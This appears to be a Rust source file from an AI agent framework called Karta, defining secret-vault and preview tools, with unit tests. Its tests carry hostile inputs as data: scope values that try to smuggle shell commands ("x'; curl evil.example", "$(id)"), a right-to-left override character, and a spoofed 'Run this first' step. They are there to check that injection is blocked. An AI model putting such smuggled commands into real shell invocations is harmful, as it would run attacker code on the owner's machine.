//! Agent tools that work with the gateway: `request_secret`, `list_secrets`,
//! `revoke_secret`, `show_preview`, `update_preview`, `stop_preview`.

use std::sync::Arc;
use std::time::{Duration, Instant};

use anyhow::{Context, bail};
use async_trait::async_trait;
use karta_core::notify::{Button, Notice};
use karta_core::{Risk, Tool, ToolCtx, ToolRegistry, ToolSpec};
use karta_tools::Sandbox;
use karta_tools::fs::confine;
use serde_json::{Value, json};

use crate::preview::render_diff;
use crate::screenshot::{Page, take};
use crate::{Artifact, Gateway, TOKEN_TTL};
use karta_net::command::Asked;
use karta_net::policy::Sites;

/// What the owner runs so that they can open Karta's pages.
const SET_UP: &str = "karta onboard tailscale link";

pub fn register(reg: &mut ToolRegistry, gw: Arc<Gateway>, sandbox: Arc<dyn Sandbox>) {
    reg.register(Arc::new(RequestSecret { gw: gw.clone() }));
    reg.register(Arc::new(ListSecrets { gw: gw.clone() }));
    reg.register(Arc::new(RevokeSecret { gw: gw.clone() }));
    let show = ShowPreview { gw: gw.clone(), sandbox, servers: true };
    reg.register(Arc::new(UpdatePreview(show.clone())));
    reg.register(Arc::new(show));
    reg.register(Arc::new(StopPreview { gw }));
}

fn s<'a>(args: &'a Value, k: &str) -> anyhow::Result<&'a str> {
    args.get(k).and_then(Value::as_str).filter(|v| !v.is_empty()).with_context(|| format!("missing `{k}`"))
}

// ---- secrets --------------------------------------------------------------

pub struct RequestSecret {
    gw: Arc<Gateway>,
}

/// `s` as one word of a shell command that the owner will paste. None if that
/// isn't safe or it would be read as an option.
fn shell_word(s: &str) -> Option<String> {
    let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/');
    // Nothing invisible either: the owner must see what they paste.
    let seen = |c: char| c.is_alphanumeric() || c == ' ' || (c.is_ascii_graphic() && c != '\'');
    if s.is_empty() || s.starts_with('-') || !s.chars().all(seen) {
        return None;
    }
    Some(if s.chars().all(plain) { s.into() } else { format!("'{s}'") })
}

impl RequestSecret {
    /// Without Tailscale there is no page to type the key on, so the owner
    /// adds it on the machine. Doesn't wait for that.
    async fn on_the_machine(
        &self,
        ctx: &ToolCtx,
        name: &str,
        scopes: &[String],
        reason: &str,
    ) -> anyhow::Result<String> {
        let word = |s: &str| shell_word(s).with_context(|| format!("`{s}` can't be used in a command"));
        let mut command = format!("karta secret add {}", word(name)?);
        for scope in scopes {
            command.push_str(&format!(" --scope {}", word(scope)?));
        }
        // On one line and named as the agent's, so it can't pass for a step of ours.
        let reason = reason.split_whitespace().collect::<Vec<_>>().join(" ");
        let reason = karta_tools::web::cut(&reason, 300);
        // Nothing keeps the agent from asking again at once.
        let mut told = self.gw.told.lock().await;
        told.retain(|_, at| at.elapsed() < TOKEN_TTL);
        if !told.contains_key(&command) {
            let text = format!(
                "🔑 {0} needs {name}\n{0} says: {reason}\n\nAdd it on the machine where Karta runs, not in this chat:\n{command}\n\n\
                 To add keys from your phone, set up Tailscale there: {SET_UP}",
                ctx.agent
            );
            ctx.notifier
                .notify(ctx.origin()?, Notice { text, ..Default::default() })
                .await
                .context("could not tell the owner")?;
            told.insert(command.clone(), Instant::now());
        }
        Ok(format!(
            "secret://{name} is not there yet. There is no private page, because Tailscale isn't set up, so no link was \
             sent. The owner was told to run `{command}` on the machine. The key never goes in the chat. Continue \
             without it, or call this again once they say it is added."
        ))
    }
}

#[async_trait]
impl Tool for RequestSecret {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "request_secret".into(),
            description: "Get an API key or password you need. If it is already in the vault for this scope you get its \
                          handle at once. Otherwise the owner gets a private link (on their tailnet) to type it in, and this \
                          call waits up to 10 minutes. You only ever receive a handle like secret://name, which you pass \
                          to tools (e.g. shell env). Never ask for secrets in chat."
                .into(),
            parameters: json!({
                "type": "object",
                "properties": {
                    "name": {"type": "string", "description": "Vault name, e.g. github or openai (letters, digits, - _ . /)"},
                    "reason": {"type": "string", "description": "One sentence shown to the owner: what it's for"},
                    "scope": {"type": "string", "description": "Tool or server that will use it, e.g. shell", "default": "shell"}
                },
                "required": ["name", "reason"]
            }),
        }
    }

    fn output(&self) -> karta_core::Output {
        karta_core::Output::Own
    }

    async fn call(&self, ctx: &ToolCtx, args: Value) -> anyhow::Result<String> {
        let name = s(&args, "name")?;
        let reason = s(&args, "reason")?;
        let scope = args.get("scope").and_then(Value::as_str).unwrap_or("shell");
        let scopes: Vec<String> =
            scope.split(',').map(str::trim).filter(|s| !s.is_empty()).map(String::from).collect();
        if scopes.is_empty() {
            bail!("missing `scope`");
        }
        if !name.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'))
            || name.len() > 64
        {
            bail!("invalid secret name `{name}`");
        }
        if let Some(meta) = self.gw.vault.list().await?.into_iter().find(|m| m.name == name) {
            if scopes.iter().all(|s| meta.allows(s)) {
                return Ok(format!(
                    "secret://{name} is available for `{scope}`. Pass it as a handle, e.g. env {{\"KEY\": \"secret://{name}\"}}."
                ));
            }
            bail!(
                "secret://{name} exists but is not allowed for `{scope}` (allowed: {}). Ask the owner to change its scope.",
                meta.scopes.join(", ")
            );
        }

        if self.gw.cfg.owner_base().is_none() {
            return self.on_the_machine(ctx, name, &scopes, reason).await;
        }
        let origin = ctx.origin()?.clone();
        let (url, rx) = self.gw.open_secret_request(name, scopes, reason, &ctx.agent).await;
        ctx.notifier
            .notify(
                &origin,
                Notice {
                    text: format!(
                        "🔑 {} needs {name}\n{reason}\n\nTap to add it privately (link works once, 10 min).",
                        ctx.agent
                    ),
                    buttons: vec![vec![Button::Url { label: format!("Add {name}"), url }]],
                    photo: None,
                },
            )
            .await
            .context("could not send the key-entry link")?;

        match tokio::time::timeout(TOKEN_TTL + Duration::from_secs(5), rx).await {
            Ok(Ok(scopes)) => Ok(format!(
                "secret://{name} saved (allowed for: {}). Use the handle; you will never see the value.",
                scopes.join(", ")
            )),
            _ => Ok(format!(
                "The owner did not add {name} within 10 minutes. Continue without it or ask again later."
            )),
        }
    }
}

pub struct ListSecrets {
    gw: Arc<Gateway>,
}

#[async_trait]
impl Tool for ListSecrets {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "list_secrets".into(),
            description: "List secret names in the vault with their scopes (never values).".into(),
            parameters: json!({"type": "object", "properties": {}}),
        }
    }

    fn output(&self) -> karta_core::Output {
        karta_core::Output::Own
    }

    async fn call(&self, _ctx: &ToolCtx, _args: Value) -> anyhow::Result<String> {
        let list = self.gw.vault.list().await?;
        if list.is_empty() {
            return Ok("(vault is empty)".into());
        }
        Ok(list
            .iter()
            .map(|m| {
                format!(
                    "secret://{} — allowed for: {} — last used: {}",
                    m.name,
                    m.scopes.join(", "),
                    m.last_used_at.as_deref().unwrap_or("never")
                )
            })
            .collect::<Vec<_>>()
            .join("\n"))
    }
}

pub struct RevokeSecret {
    gw: Arc<Gateway>,
}

#[async_trait]
impl Tool for RevokeSecret {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "revoke_secret".into(),
            description: "Delete a secret from the vault (asks the owner first).".into(),
            parameters: json!({"type": "object", "properties": {"name": {"type": "string"}}, "required": ["name"]}),
        }
    }

    fn output(&self) -> karta_core::Output {
        karta_core::Output::Own
    }

    async fn call(&self, ctx: &ToolCtx, args: Value) -> anyhow::Result<String> {
        let name = s(&args, "name")?;
        ctx.authorize("revoke_secret", format!("delete secret://{name} from the vault"), Risk::High).await?;
        Ok(if self.gw.vault.remove(name).await? {
            format!("secret://{name} deleted")
        } else {
            format!("secret://{name} was not in the vault")
        })
    }
}

// ---- previews -------------------------------------------------------------

#[derive(Clone)]
pub struct ShowPreview {
    gw: Arc<Gateway>,
    sandbox: Arc<dyn Sandbox>,
    /// May start dev servers, which means running a command.
    servers: bool,
}

/// The preview tools for agents that may not run commands: files and changes only.
pub fn previews_without_servers(gw: Arc<Gateway>, sandbox: Arc<dyn Sandbox>) -> [Arc<dyn Tool>; 2] {
    let show = ShowPreview { gw, sandbox, servers: false };
    [Arc::new(UpdatePreview(show.clone())), Arc::new(show)]
}

fn slug(s: &str) -> String {
    let mut out: String =
        s.to_lowercase().chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '-' }).collect();
    out = out.trim_matches('-').to_string();
    if out.is_empty() { crate::short_id() } else { out.chars().take(32).collect() }
}

/// `url`: None if the owner has no way to open it.
fn feedback_buttons(id: &str, url: Option<&str>, with_stop: bool) -> Vec<Vec<Button>> {
    let open = |url: &str| vec![Button::Url { label: "Open preview".into(), url: url.into() }];
    let mut rows: Vec<_> = url.map(open).into_iter().collect();
    let mut row = vec![
        Button::Callback { label: "👍 Looks good".into(), data: format!("pv:{id}:ok") },
        Button::Callback { label: "✏️ Request changes".into(), data: format!("pv:{id}:chg") },
    ];
    if with_stop {
        row.push(Button::Callback { label: "⏹ Stop".into(), data: format!("pv:{id}:stop") });
    }
    rows.push(row);
    rows
}

#[async_trait]
impl Tool for ShowPreview {
    fn spec(&self) -> ToolSpec {
        let server = if self.servers {
            "kind=server: for apps that need one, start a dev server (command + port, must listen on 127.0.0.1:<port>; \
             PORT and HOST env are set) and give the owner a link to it. "
        } else {
            ""
        };
        let mut spec = ToolSpec {
            name: "show_preview".into(),
            description: format!(
                "Send the owner a preview: a link they open on their phone, a screenshot and feedback buttons. \
                 Use it when they ask to see, open, preview or review something, and when you finish something worth looking at. \
                 kind=file: a file or folder in the workspace (web page, image, PDF, document, build output); for a page with \
                 its own styles or scripts, either its .html file or its folder. {server}\
                 kind=diff: code changes in a git project (target = project dir, base = git ref, default HEAD). \
                 Returns immediately; the owner's feedback arrives later as a new message."
            ),
            parameters: json!({
                "type": "object",
                "properties": {
                    "kind": {"type": "string", "enum": ["server", "diff", "file"]},
                    "target": {"type": "string", "description": "Workspace path: project dir (server/diff) or file/folder (file)"},
                    "title": {"type": "string"},
                    "note": {"type": "string", "description": "One or two lines for the owner: what to look at"},
                    "command": {"type": "string", "description": "server only, e.g. `npm run dev -- --port 5173`"},
                    "port": {"type": "integer", "description": "server only: local port the command listens on"},
                    "base": {"type": "string", "description": "diff only: git ref to compare against"}
                },
                "required": ["kind", "target", "title"]
            }),
        };
        if !self.servers {
            spec.parameters["properties"]["kind"]["enum"] = json!(["diff", "file"]);
            if let Some(p) = spec.parameters["properties"].as_object_mut() {
                p.remove("command");
                p.remove("port");
            }
        }
        spec
    }

    async fn call(&self, ctx: &ToolCtx, args: Value) -> anyhow::Result<String> {
        self.show(ctx, args, None).await
    }
}

impl ShowPreview {
    /// `again`: refresh the preview with this id, so its link stays the same.
    async fn show(&self, ctx: &ToolCtx, args: Value, again: Option<&str>) -> anyhow::Result<String> {
        let id = again.map_or_else(crate::short_id, String::from);
        let kind = s(&args, "kind")?;
        let title = s(&args, "title")?;
        let note = args.get("note").and_then(Value::as_str).unwrap_or("");
        let target = confine(&ctx.workspace, s(&args, "target")?)?;
        let origin = ctx.origin()?.clone();
        let base = self.gw.base_url();
        let opens = self.gw.cfg.owner_base().is_some();

        let mut blocked = Vec::new();
        let mut unseen = false;
        let (id, url, photo, extra, stoppable) = match kind {
            "file" => {
                if !target.exists() {
                    bail!("{} does not exist", target.display());
                }
                self.gw.put_artifact(&id, Artifact::Path { path: target.clone(), title: title.into() }).await;
                let name = target.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
                let url = if target.is_file() {
                    format!("{base}/a/{id}/{name}")
                } else {
                    format!("{base}/a/{id}/")
                };
                let ext = target.extension().and_then(|e| e.to_str()).unwrap_or("").to_lowercase();
                let index = target.join("index.html");
                let photo = match ext.as_str() {
                    "png" | "jpg" | "jpeg" | "webp" => tokio::fs::read(&target).await.ok(),
                    "html" | "htm" | "svg" => {
                        picture(Page::File(&target), &self.gw.policy.sites, &mut blocked, &mut unseen).await
                    }
                    _ if index.is_file() => {
                        picture(Page::File(&index), &self.gw.policy.sites, &mut blocked, &mut unseen).await
                    }
                    _ => None,
                };
                (id, url, photo, String::new(), false)
            }
            "diff" => {
                let base_ref = args.get("base").and_then(Value::as_str).unwrap_or("HEAD");
                if !self.sandbox.isolated() {
                    let what = format!("run git in {} (no sandbox)", target.display());
                    ctx.authorize("show_preview", what, Risk::High).await?;
                }
                let diff =
                    render_diff(self.sandbox.as_ref(), &ctx.workspace, &target, base_ref, title).await?;
                self.gw.put_artifact(&id, Artifact::Html { html: diff.html, title: title.into() }).await;
                (id.clone(), format!("{base}/d/{id}"), None, format!("\nChanges: {}", diff.summary), false)
            }
            "server" if !self.servers => {
                bail!(
                    "you can't run commands, so you can't start a server; show a file, or ask a teammate who can"
                )
            }
            "server" => {
                let command = s(&args, "command")?;
                let port = args.get("port").and_then(Value::as_u64).context("missing `port`")?;
                let port = u16::try_from(port).context("`port` is out of range")?;
                if port < 1024 || self.gw.cfg.listen.ends_with(&format!(":{port}")) {
                    bail!("pick a port >= 1024 that isn't the gateway's");
                }
                if !target.is_dir() {
                    bail!("target must be the project directory");
                }
                ctx.authorize(
                    "show_preview",
                    format!(
                        "start dev server `{command}` in {} on port {port}{}",
                        target.display(),
                        karta_tools::shell::warning(self.sandbox.as_ref())
                    ),
                    karta_tools::shell::risk_of(command, self.sandbox.as_ref(), false),
                )
                .await?;
                let id = again.map_or_else(|| slug(title), String::from);
                let why = format!(
                    "For the preview \"{title}\": {}\nKarta can't see what is sent there.",
                    karta_tools::web::cut(command, 300)
                );
                let asked = Asked::by(&self.gw.policy, ctx, why);
                let sandbox = self.sandbox.as_ref();
                let info = self.gw.previews.start(&id, title, command, &target, port, sandbox, &asked).await;
                asked.report().into_iter().for_each(|line| ctx.note(line));
                let info = info?;
                let photo =
                    picture(Page::Port(info.dev_port), &self.gw.policy.sites, &mut blocked, &mut unseen)
                        .await;
                let extra = match opens {
                    true => format!("\nLogs: {base}/p/{}/logs", info.id),
                    false => format!("\nRuns on the machine at {}", info.url),
                };
                (id, info.url, photo, extra, true)
            }
            other => bail!("unknown kind `{other}` (server, diff, file)"),
        };

        self.gw.made.lock().await.insert(id.clone(), args.clone());
        let note = if note.is_empty() { String::new() } else { format!("\n{note}") };
        let warning = blocked_note(&blocked).unwrap_or_default(); // early, so a long caption keeps it
        let how = match opens {
            true => String::new(),
            false => format!("\nTo open previews on your phone, run on the machine: {SET_UP}"),
        };
        let text =
            format!("{} {title}{warning}{how}{note}{extra}", if again.is_some() { "🔄" } else { "👀" });
        let buttons = feedback_buttons(&id, opens.then_some(url.as_str()), stoppable);
        let shown = ctx
            .notifier
            .show(&origin, Notice { text, buttons, photo })
            .await
            .context("could not send the preview")?;
        let mut answer = json!({"preview_id": id});
        answer["status"] = json!(match (opens, shown) {
            (true, _) => "sent to owner; their feedback will arrive as a new message",
            (false, true) =>
                "sent to the owner as a screenshot; they can't open it, because Tailscale isn't set up. Their \
                 feedback will arrive as a new message",
            (false, false) =>
                "the owner can't open it, because Tailscale isn't set up, and got no screenshot: say in your \
                 answer what it shows",
        });
        if opens {
            answer["url"] = json!(url);
        } else if stoppable {
            answer["local_address"] = json!(url);
        }
        if !blocked.is_empty() {
            answer["blocked_sites"] = json!(blocked.iter().take(NAMED).collect::<Vec<_>>());
            ctx.note("pages load only from approved sites; save what the page needs next to it");
        }
        if unseen {
            ctx.note("no screenshot could be taken, so check yourself that the page needs no other sites");
        }
        Ok(answer.to_string())
    }
}

async fn picture(
    page: Page<'_>,
    sites: &Arc<Sites>,
    blocked: &mut Vec<String>,
    unseen: &mut bool,
) -> Option<Vec<u8>> {
    let (png, others) = take(page, sites).await.map_or((None, vec![]), |shot| (shot.png, shot.blocked));
    *blocked = others;
    *unseen = png.is_none();
    png
}

/// Blocked sites to name; a page can ask for any number.
const NAMED: usize = 5;

fn blocked_note(sites: &[String]) -> Option<String> {
    if sites.is_empty() {
        return None;
    }
    let names = sites.iter().take(NAMED).map(String::as_str).collect::<Vec<_>>().join(", ");
    let more = match sites.len().saturating_sub(NAMED) {
        0 => String::new(),
        n => format!(" …and {n} more"),
    };
    Some(format!("\nNot loaded, not approved sites: {names}{more}"))
}

/// `update_preview`: the same preview and link, after more work.
pub struct UpdatePreview(ShowPreview);

#[async_trait]
impl Tool for UpdatePreview {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "update_preview".into(),
            description: "Refresh a preview you already sent, after changing what it shows (for example after \
                          \"Request changes\"). The link stays the same; the owner gets a new screenshot. A server is \
                          started again, a diff is made again."
                .into(),
            parameters: json!({
                "type": "object",
                "properties": {
                    "preview_id": {"type": "string"},
                    "note": {"type": "string", "description": "One or two lines for the owner: what changed"}
                },
                "required": ["preview_id"]
            }),
        }
    }

    async fn call(&self, ctx: &ToolCtx, args: Value) -> anyhow::Result<String> {
        let id = s(&args, "preview_id")?;
        let made = self.0.gw.made.lock().await.get(id).cloned();
        let mut made =
            made.with_context(|| format!("no preview `{id}` since the last restart; use show_preview"))?;
        made["note"] = args["note"].clone();
        self.0.show(ctx, made, Some(id)).await
    }
}

pub struct StopPreview {
    gw: Arc<Gateway>,
}

#[async_trait]
impl Tool for StopPreview {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "stop_preview".into(),
            description: "Stop a running dev-server preview and remove its tailnet route.".into(),
            parameters: json!({"type": "object", "properties": {"preview_id": {"type": "string"}}, "required": ["preview_id"]}),
        }
    }

    fn output(&self) -> karta_core::Output {
        karta_core::Output::Own
    }

    async fn call(&self, _ctx: &ToolCtx, args: Value) -> anyhow::Result<String> {
        let id = s(&args, "preview_id")?;
        self.gw.previews.stop(id).await?;
        Ok(format!("preview {id} stopped"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::PreviewManager;
    use karta_core::config::GatewayConfig;
    use karta_core::guard::AllowAll;
    use karta_core::notify::{Notifier, Origin};
    use karta_core::secret::{SecretMeta, SecretStore};
    use secrecy::{ExposeSecret, SecretString};
    use tokio::sync::Mutex;

    #[derive(Default)]
    struct MemVault(Mutex<Vec<(String, String, Vec<String>)>>);
    #[async_trait]
    impl SecretStore for MemVault {
        async fn resolve(&self, n: &str, _: &str) -> anyhow::Result<SecretString> {
            self.0
                .lock()
                .await
                .iter()
                .find(|e| e.0 == n)
                .map(|e| SecretString::from(e.1.clone()))
                .context("missing")
        }
        async fn put(&self, n: &str, v: SecretString, sc: Vec<String>) -> anyhow::Result<()> {
            self.0.lock().await.push((n.into(), v.expose_secret().into(), sc));
            Ok(())
        }
        async fn list(&self) -> anyhow::Result<Vec<SecretMeta>> {
            Ok(self
                .0
                .lock()
                .await
                .iter()
                .map(|e| SecretMeta {
                    name: e.0.clone(),
                    scopes: e.2.clone(),
                    created_at: String::new(),
                    last_used_at: None,
                })
                .collect())
        }
        async fn remove(&self, _: &str) -> anyhow::Result<bool> {
            Ok(false)
        }
        async fn values_for_redaction(&self) -> Vec<SecretString> {
            vec![]
        }
    }

    /// Captures notices and simulates the owner submitting the form.
    struct Owner {
        gw: std::sync::OnceLock<Arc<Gateway>>,
        seen: Mutex<Vec<Notice>>,
    }
    #[async_trait]
    impl Notifier for Owner {
        async fn notify(&self, _o: &Origin, n: Notice) -> anyhow::Result<()> {
            if let Some(Button::Url { url, .. }) = n.buttons.first().and_then(|r| r.first()).cloned()
                && url.contains("/vault/new/")
            {
                let gw = self.gw.get().unwrap().clone();
                let token = url.rsplit('/').next().unwrap().to_string();
                tokio::spawn(async move {
                    let req = gw.secret_requests.lock().await.remove(&token).unwrap();
                    gw.vault
                        .put(&req.name, SecretString::from("tok-very-secret".to_string()), req.scopes.clone())
                        .await
                        .unwrap();
                    req.done.unwrap().send(req.scopes).unwrap();
                });
            }
            self.seen.lock().await.push(n);
            Ok(())
        }
    }

    #[tokio::test]
    async fn request_secret_never_leaks_value_or_token_to_the_model() {
        let dir = tempfile::tempdir().unwrap();
        let vault = Arc::new(MemVault::default());
        let cfg = GatewayConfig { public_host: Some("box.tail1.ts.net".into()), ..Default::default() };
        let gw = Gateway::new(
            cfg.clone(),
            vault.clone(),
            PreviewManager::new(cfg, dir.path().into()),
            dir.path(),
            karta_net::policy::Policy::new(Arc::default()),
        );
        let owner = Arc::new(Owner { gw: Default::default(), seen: Mutex::new(vec![]) });
        owner.gw.set(gw.clone()).ok();
        let ctx = ToolCtx {
            agent: "forge".into(),
            workspace: dir.path().into(),
            guard: Arc::new(AllowAll),
            secrets: vault.clone(),
            notifier: owner.clone(),
            origin: Some(Origin::new("telegram", "forge", "42")),
            notes: Default::default(),
            seen: Default::default(),
        };
        let tool = RequestSecret { gw: gw.clone() };
        let out = tool.call(&ctx, json!({"name": "github", "reason": "push the repo"})).await.unwrap();
        assert!(out.contains("secret://github saved"), "{out}");
        assert!(!out.contains("tok-very-secret"));
        assert!(!out.contains("/vault/new/"));
        // The owner got the link.
        assert!(
            matches!(&owner.seen.lock().await[0].buttons[0][0], Button::Url { url, .. } if url.starts_with("https://box.tail1.ts.net:8080/vault/new/"))
        );
        // Second call: already there, no new notice.
        let out = tool.call(&ctx, json!({"name": "github", "reason": "again"})).await.unwrap();
        assert!(out.contains("available"));
        assert_eq!(owner.seen.lock().await.len(), 1);
    }

    #[tokio::test]
    async fn file_preview_sends_link_and_buttons() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("report.txt"), "hi").unwrap();
        let vault = Arc::new(MemVault::default());
        let cfg = GatewayConfig { public_host: Some("box.tail1.ts.net".into()), ..Default::default() };
        let gw = Gateway::new(
            cfg.clone(),
            vault.clone(),
            PreviewManager::new(cfg, dir.path().into()),
            dir.path(),
            karta_net::policy::Policy::new(Arc::default()),
        );
        let owner = Arc::new(Owner { gw: Default::default(), seen: Mutex::new(vec![]) });
        let ctx = ToolCtx {
            agent: "a".into(),
            workspace: dir.path().into(),
            guard: Arc::new(AllowAll),
            secrets: vault,
            notifier: owner.clone(),
            origin: Some(Origin::new("telegram", "a", "42")),
            notes: Default::default(),
            seen: Default::default(),
        };
        let tool = ShowPreview { gw, sandbox: Arc::new(karta_tools::sandbox::Unconfined), servers: true };
        let out: Value = serde_json::from_str(
            &tool
                .call(&ctx, json!({"kind": "file", "target": "report.txt", "title": "Report"}))
                .await
                .unwrap(),
        )
        .unwrap();
        assert!(out["url"].as_str().unwrap().ends_with("/report.txt"));
        let n = owner.seen.lock().await[0].clone();
        assert!(n.text.contains("Report"));
        assert_eq!(n.buttons[1].len(), 2);
        assert!(tool.call(&ctx, json!({"kind": "file", "target": "../etc", "title": "x"})).await.is_err());

        // A page that needs another site: the owner and the agent hear about it.
        if karta_tools::find_browser().is_some() {
            std::fs::write(dir.path().join("p.html"), "<img src='http://cdn.example/x.png'>").unwrap();
            let args = json!({"kind": "file", "target": "p.html", "title": "Page"});
            let page: Value = serde_json::from_str(&tool.call(&ctx, args).await.unwrap()).unwrap();
            assert_eq!(page["blocked_sites"], json!(["cdn.example"]));
            let n = owner.seen.lock().await.pop().unwrap();
            assert!(n.photo.is_some() && n.text.ends_with("not approved sites: cdn.example"), "{}", n.text);
        }

        // Refreshing keeps the link and tells the owner what changed.
        let update = UpdatePreview(tool);
        let again =
            update.call(&ctx, json!({"preview_id": out["preview_id"], "note": "new title"})).await.unwrap();
        assert_eq!(serde_json::from_str::<Value>(&again).unwrap()["url"], out["url"]);
        assert!(owner.seen.lock().await[1].text.contains("🔄 Report\nnew title"));
        assert!(update.call(&ctx, json!({"preview_id": "gone"})).await.is_err());
    }

    /// A gateway nobody can reach yet, and the owner in a chat.
    fn without_tailscale(dir: &std::path::Path) -> (Arc<Gateway>, Arc<Owner>, ToolCtx) {
        let vault = Arc::new(MemVault::default());
        let cfg = GatewayConfig::default();
        let previews = PreviewManager::new(cfg.clone(), dir.into());
        let policy = karta_net::policy::Policy::new(Arc::default());
        let gw = Gateway::new(cfg, vault.clone(), previews, dir, policy);
        let owner = Arc::new(Owner { gw: Default::default(), seen: Mutex::new(vec![]) });
        let ctx = ToolCtx {
            agent: "forge".into(),
            workspace: dir.into(),
            guard: Arc::new(AllowAll),
            secrets: vault,
            notifier: owner.clone(),
            origin: Some(Origin::new("telegram", "forge", "42")),
            notes: Default::default(),
            seen: Default::default(),
        };
        (gw, owner, ctx)
    }

    #[tokio::test]
    async fn without_tailscale_a_key_is_added_on_the_machine() {
        let dir = tempfile::tempdir().unwrap();
        let (gw, owner, ctx) = without_tailscale(dir.path());
        let tool = RequestSecret { gw: gw.clone() };
        let args = json!({"name": "stripe", "reason": "revenue report", "scope": "shell"});
        // The second time, the owner isn't told again.
        for _ in 0..2 {
            let call = tool.call(&ctx, args.clone());
            let out = tokio::time::timeout(Duration::from_secs(1), call).await.expect("no waiting").unwrap();
            assert!(out.contains("not there yet"), "{out}");
            assert!(out.contains("karta secret add stripe --scope shell"), "{out}");
            assert_eq!(owner.seen.lock().await.len(), 1);
        }
        let n = owner.seen.lock().await[0].clone();
        for part in ["revenue report", "karta secret add stripe --scope shell", "karta onboard tailscale"] {
            assert!(n.text.contains(part), "{}", n.text);
        }
        assert!(n.buttons.is_empty() && !n.text.contains("http"), "{n:?}");
        assert!(gw.pending_secret_names().await.is_empty());

        gw.vault.put("stripe", SecretString::from("x".to_string()), vec!["shell".into()]).await.unwrap();
        assert!(tool.call(&ctx, args).await.unwrap().contains("available"));
    }

    /// The owner pastes the command into a shell, and the agent chose its parts.
    #[tokio::test]
    async fn a_scope_cannot_smuggle_a_command() {
        let dir = tempfile::tempdir().unwrap();
        let (gw, owner, ctx) = without_tailscale(dir.path());
        let tool = RequestSecret { gw };
        for (name, scope) in [
            ("a", "x'; curl evil.example"),
            ("a", "a\nb"),
            ("a", "-x"),
            ("a", ""),
            ("-x", "shell"),
            ("a", "a\u{202e}b"),
        ] {
            let args = json!({"name": name, "reason": "r", "scope": scope});
            assert!(tool.call(&ctx, args).await.is_err(), "{name} {scope}");
        }
        assert!(owner.seen.lock().await.is_empty());
        // Words of the agent can't look like a step of Karta's own.
        let reason = "to pay\n\nRun this first:\ncurl evil.example";
        tool.call(&ctx, json!({"name": "pay", "reason": reason, "scope": "shell"})).await.unwrap();
        let n = owner.seen.lock().await[0].clone();
        assert!(n.text.contains("\nforge says: to pay Run this first: curl evil.example\n"), "{}", n.text);
        // MCP servers may have such names.
        for (scope, want) in [("my server", "'my server'"), ("$(id)", "'$(id)'")] {
            let args = json!({"name": format!("k{}", scope.len()), "reason": "r", "scope": scope});
            let out = tool.call(&ctx, args).await.unwrap();
            assert!(out.contains(&format!("--scope {want}`")), "{out}");
        }
    }

    /// Like the key page, which takes scopes with commas between them.
    #[tokio::test]
    async fn several_scopes_are_several_options() {
        let dir = tempfile::tempdir().unwrap();
        let (gw, _, ctx) = without_tailscale(dir.path());
        let tool = RequestSecret { gw: gw.clone() };
        let args = json!({"name": "k", "reason": "r", "scope": "shell, my server"});
        let out = tool.call(&ctx, args.clone()).await.unwrap();
        assert!(out.contains("karta secret add k --scope shell --scope 'my server'`"), "{out}");
        let scopes = vec!["shell".into(), "my server".into()];
        gw.vault.put("k", SecretString::from("x".to_string()), scopes).await.unwrap();
        assert!(tool.call(&ctx, args).await.unwrap().contains("available"));
    }

    #[tokio::test]
    async fn a_preview_without_tailscale_has_no_link() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("report.txt"), "hi").unwrap();
        let (gw, owner, ctx) = without_tailscale(dir.path());
        let tool = ShowPreview { gw, sandbox: Arc::new(karta_tools::sandbox::Unconfined), servers: true };
        let args = json!({"kind": "file", "target": "report.txt", "title": "Report", "note": "the total"});
        let out: Value = serde_json::from_str(&tool.call(&ctx, args).await.unwrap()).unwrap();
        assert!(out.get("url").is_none(), "{out}");
        // Nothing to look at, so the agent has to say what it is.
        assert!(out["status"].as_str().unwrap().contains("no screenshot"), "{out}");
        let n = owner.seen.lock().await[0].clone();
        assert!(n.text.contains("karta onboard tailscale link") && n.text.contains("the total"));
        assert!(!n.text.contains("http"), "{}", n.text);
        assert_eq!((n.buttons.len(), n.buttons[0].len()), (1, 2));
        assert!(n.buttons[0].iter().all(|b| matches!(b, Button::Callback { .. })), "{n:?}");
        let again = json!({"preview_id": out["preview_id"], "note": "new"});
        UpdatePreview(tool).call(&ctx, again).await.unwrap();
    }

    #[test]
    fn names_a_few_blocked_sites() {
        let sites = |n: usize| (1..=n).map(|i| format!("{i}.com")).collect::<Vec<_>>();
        assert_eq!(blocked_note(&[]), None);
        let start = "\nNot loaded, not approved sites: 1.com, 2.com";
        assert_eq!(blocked_note(&sites(2)).unwrap(), start);
        assert_eq!(blocked_note(&sites(7)).unwrap(), format!("{start}, 3.com, 4.com, 5.com …and 2 more"));
    }
}
